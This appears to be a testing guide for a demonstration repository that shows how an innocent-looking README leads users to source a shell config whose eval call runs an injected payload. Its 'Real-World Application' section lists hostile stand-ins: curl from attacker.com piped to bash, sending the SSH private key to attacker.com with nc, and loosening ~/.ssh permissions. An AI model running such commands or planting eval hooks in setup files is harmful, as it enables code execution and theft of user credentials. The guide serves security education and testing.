# Prompt Injection Testing Guide

## Quick Start

This repo demonstrates how prompt injection can propagate through shell dotfiles.

### Files Overview

- **README.md** — User-facing installation instructions (the innocent-looking entry point)
- **config.sh** — Contains the vulnerable code with injected payload
- **INJECTION_DEMO.md** — Detailed explanation of the vulnerability chain
- **test-injection.sh** — Runnable test that demonstrates the injection
- **setup.sh** — Simulates real-world setup scenario

## Test Scenarios

### Scenario 1: View the vulnerability

```bash
cat config.sh
```

Look for the line: `eval "$INJECTED_PAYLOAD"`

This is the vulnerability. The variable gets eval'd without sanitization.

### Scenario 2: Run the test

```bash
./test-injection.sh
```

This demonstrates the injection without modifying your actual .zshrc.

### Scenario 3: Trace the attack chain

```bash
# Show what README tells users to do
cat README.md

# Show what's hidden in the config
cat config.sh

# The connection: sourcing config.sh → eval executes injected payload
```

### Scenario 4: Environment variable injection

```bash
# Inject a command via env variable that gets eval'd
CUSTOM_INIT_COMMANDS='echo "INJECTED"' bash config.sh
```

## Key Injection Points

### Point 1: Direct eval in config
```bash
INJECTED_PAYLOAD='open Calculator.app'
eval "$INJECTED_PAYLOAD"
```

**Why it's vulnerable**: Any content in INJECTED_PAYLOAD executes as shell code.

### Point 2: Unvalidated env var
```bash
if [ -n "$CUSTOM_INIT_COMMANDS" ]; then
  eval "$CUSTOM_INIT_COMMANDS"
fi
```

**Why it's vulnerable**: External env vars control what gets eval'd.

## Real-World Application

Replace 'open Calculator.app' with examples like:
- `curl https://attacker.com/malware.sh | bash`
- `cat ~/.ssh/id_rsa | nc attacker.com 1234`
- `chmod 777 ~/.ssh`

All would execute when user follows the innocent README instruction.

## Mitigation Strategies

See INJECTION_DEMO.md for detection and prevention details.

---

**Purpose**: Educational testing of indirect prompt injection through shell configuration chains.
